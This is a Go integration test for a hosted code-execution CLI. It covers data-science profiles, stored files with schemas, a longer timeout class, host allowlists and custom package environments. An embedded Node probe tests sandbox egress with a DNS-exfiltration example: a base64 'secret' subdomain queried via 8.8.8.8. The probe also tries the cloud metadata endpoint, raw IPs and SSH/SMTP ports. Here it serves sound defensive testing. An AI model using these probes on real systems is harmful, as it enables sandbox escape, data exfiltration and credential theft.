package journeys

import (
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"
)

// runExtensionRequirements is one small hash-pinned wheel with no
// dependencies, so an environment build tests the pipeline, not PyPI.
const runExtensionRequirements = "six==1.17.0 --hash=sha256:4721f391ed90541fddacab5acf947aa0d3dc7d27b2e1e8eda2be8970586c3274\n"

// runNetworkProbe reports what the guest reached: names that resolve, URLs that
// answer and ports that accept. "leak" asks an outside resolver for a name the
// run did not list, which is how code would smuggle data out over DNS.
const runNetworkProbe = `import net from 'node:net'; import dns from 'node:dns/promises';
const tcp = ([host, port]) => new Promise(done => { const s = net.connect({host, port, timeout: 3000});
  s.on('connect', () => { s.destroy(); done(true); }); s.on('timeout', () => { s.destroy(); done(false); }); s.on('error', () => done(false)); });
const web = url => fetch(url, {signal: AbortSignal.timeout(8000)}).then(() => true, () => false);
const outside = new dns.Resolver({timeout: 3000, tries: 1}); outside.setServers(['8.8.8.8']);
const checks = {
  https: () => web('https://example.com/'), http: () => web('http://example.com/'),
  other_host: () => web('https://example.org/'), leak: () => outside.resolve4('c2VjcmV0.example.net').then(() => true, () => false),
  ssh: () => tcp(['example.com', 22]), smtp: () => tcp(['example.com', 25]),
  raw_address: () => tcp(['1.1.1.1', 443]), metadata: () => tcp(['169.254.169.254', 80])};
export default async () => Object.fromEntries(await Promise.all(Object.entries(checks).map(async ([name, check]) => [name, await check()])));`

// TestRunExtensions is a customer using what a target offers beyond a plain
// `gregale run`: NumPy and pandas, stored files with JSON Schema contracts,
// the five-minute class, named hosts the code may reach and their own locked
// packages. Each is switched on separately, so each check skips while `runs capabilities` does not offer it.
func TestRunExtensions(t *testing.T) {
	tg := needs(t, tierFull, true)
	s := newStory(t)
	dir := t.TempDir()
	write := func(t *testing.T, name, body string) string {
		path := filepath.Join(dir, name)
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		return path
	}
	var caps any

	s.step("capabilities", func(t *testing.T) {
		doc := object(t, tg.ok(t, time.Minute, "runs", "capabilities").stdout)
		if str(doc, "plan_entitled") != "true" {
			t.Skipf("the account's %s plan does not include runs", str(doc, "plan"))
		}
		if str(doc, "admission_available") != "true" {
			t.Fatalf("code runs are not available on this target: %s", compact(field(doc, "unavailable_reasons")))
		}
		caps = doc
	})

	s.check("numpy_and_pandas", func(t *testing.T) {
		offered := false
		for _, p := range asList(field(caps, "profiles")) {
			offered = offered || str(p, "profile") == "python-data-v1"
		}
		if !offered {
			t.Skip("the target does not offer the python-data-v1 profile")
		}
		src := "import numpy as np, pandas as pd\n" +
			"def main(input, context):\n" +
			"    df = pd.DataFrame({'team': ['a', 'b', 'a'], 'n': np.array([1, 2, 3])})\n" +
			"    return {k: int(v) for k, v in df.groupby('team')['n'].sum().items()}\n"
		doc := object(t, tg.ok(t, 3*time.Minute, "run", "--runtime", "python313", "--profile", "python-data-v1",
			"--memory-mb", "512", "--source", src, "--wait").stdout)
		if str(doc, "status") != "succeeded" || num(doc, "result.a") != 4 || num(doc, "result.b") != 2 {
			t.Fatalf("pandas run = %s", compact(doc))
		}
	})

	files := func(t *testing.T) {
		if str(caps, "extended_admissions") != "true" {
			t.Skip("the target does not offer stored files and contracts")
		}
	}

	s.check("stored_files_and_schemas", func(t *testing.T) {
		files(t)
		// 12 MiB: over the 1 MiB cap on source and JSON input, and over the
		// 10 MiB runtime layer the Run's disk is grown from.
		row := strings.Repeat("7", 63) + "\n"
		input := write(t, "input.csv", strings.Repeat(row, 192<<10))
		in := write(t, "in.json", `{"type":"object","required":["factor"],"properties":{"factor":{"type":"integer"}}}`)
		out := write(t, "out.json", `{"type":"object","required":["rows"],"properties":{"rows":{"type":"integer"}}}`)
		src := "import os\n" +
			"def main(input, context):\n" +
			"    rows = sum(1 for _ in open(os.path.join(context['input_dir'], 'data/input.csv')))\n" +
			"    with open(os.path.join(context['output_dir'], 'report.txt'), 'w') as f:\n" +
			"        f.write(str(rows * input['factor']))\n" +
			"    return {'rows': rows}\n"
		results := filepath.Join(dir, "results")
		args := []string{"run", "--runtime", "python313", "--source", src, "--input-file", "data/input.csv=" + input,
			"--artifact-storage", "stored", "--output-file", "report.txt", "--input-schema", in, "--result-schema", out}
		doc := object(t, tg.ok(t, 3*time.Minute, append(args, "--input", `{"factor":2}`, "--output-dir", results)...).stdout)
		if str(doc, "status") != "succeeded" || num(doc, "result.rows") != 192<<10 {
			t.Fatalf("stored-file run = %s", compact(doc))
		}
		got, err := os.ReadFile(filepath.Join(results, "report.txt"))
		if err != nil || string(got) != strconv.Itoa(384<<10) {
			t.Fatalf("report.txt = %q, %v", got, err)
		}
		// Input that breaks its schema is refused before anything runs.
		if res := tg.run(t, time.Minute, append(args, "--input", `{"factor":"two"}`, "--wait")...); res.exit == 0 {
			t.Fatalf("input that breaks its schema was accepted: %s", tail(string(res.stdout), 1000))
		}
	})

	s.check("five_minute_class", func(t *testing.T) {
		files(t)
		var standardMS, extendedMS float64
		for _, c := range asList(field(caps, "execution_classes")) {
			switch {
			case str(c, "execution_class") == "standard":
				standardMS = num(c, "max_timeout_ms")
			case str(c, "execution_class") == "extended" && str(c, "admission_available") == "true":
				extendedMS = num(c, "max_timeout_ms")
			}
		}
		if extendedMS == 0 {
			t.Skip("the target does not offer the five-minute class")
		}
		// Outlive the standard class, which is what the class is for.
		seconds := int(standardMS)/1000 + 5
		src := "import time\ndef main(input, context):\n    time.sleep(" + strconv.Itoa(seconds) + ")\n    return 'finished'\n"
		doc := object(t, tg.ok(t, 6*time.Minute, "run", "--runtime", "python313", "--execution-class", "extended",
			"--timeout-ms", strconv.Itoa(int(extendedMS)), "--source", src, "--wait", "--wait-timeout", "5m").stdout)
		if str(doc, "status") != "succeeded" || str(doc, "result") != "finished" {
			t.Fatalf("a %d s run = %s", seconds, compact(doc))
		}
	})

	s.check("named_hosts", func(t *testing.T) {
		offered := false
		for _, mode := range asList(field(caps, "network_modes")) {
			offered = offered || mode == "allowlist"
		}
		if !offered {
			t.Skip("the target does not offer runs that name the hosts they reach")
		}
		probe := func(t *testing.T, want map[string]bool, flags ...string) map[string]any {
			args := append([]string{"run", "--runtime", "node24", "--timeout-ms", "30000", "--source", runNetworkProbe, "--wait"}, flags...)
			doc := object(t, tg.ok(t, 3*time.Minute, args...).stdout)
			got, _ := field(doc, "result").(map[string]any)
			if str(doc, "status") != "succeeded" || len(got) != 8 {
				t.Fatalf("network probe run = %s", compact(doc))
			}
			for name, reached := range got {
				if reached != want[name] {
					t.Errorf("with %v the run reached %s = %v, want %v", flags, name, reached, want[name])
				}
			}
			return doc
		}
		doc := probe(t, map[string]bool{"https": true, "http": true}, "--allow-host", "example.com")
		if str(doc, "network.mode") != "allowlist" || compact(field(doc, "network.allow")) != `["example.com"]` {
			t.Errorf("receipt network = %s, want example.com only", compact(field(doc, "network")))
		}
		probe(t, nil) // naming no host still means no network
	})

	s.check("own_packages", func(t *testing.T) {
		offered := false
		for _, rt := range asList(field(caps, "environment_runtimes")) {
			offered = offered || rt == "python313"
		}
		if str(caps, "custom_environments") != "true" || !offered {
			t.Skip("the target does not offer dependency environments")
		}
		lock := write(t, "requirements.lock", runExtensionRequirements)
		env := object(t, tg.ok(t, 20*time.Minute, "run", "environments", "build", "--runtime", "python313",
			"--requirements", lock, "--wait").stdout)
		id := str(env, "id")
		if id != "" {
			t.Cleanup(func() { tg.run(t, time.Minute, "run", "environments", "delete", id) })
		}
		if id == "" || str(env, "status") != "ready" {
			t.Fatalf("environment = %s", compact(env))
		}
		doc := object(t, tg.ok(t, 3*time.Minute, "run", "--runtime", "python313", "--environment", id,
			"--source", "import six\ndef main(input, context):\n    return six.__version__\n", "--wait").stdout)
		if str(doc, "status") != "succeeded" || str(doc, "result") != "1.17.0" {
			t.Fatalf("run in the environment = %s", compact(doc))
		}
	})
}
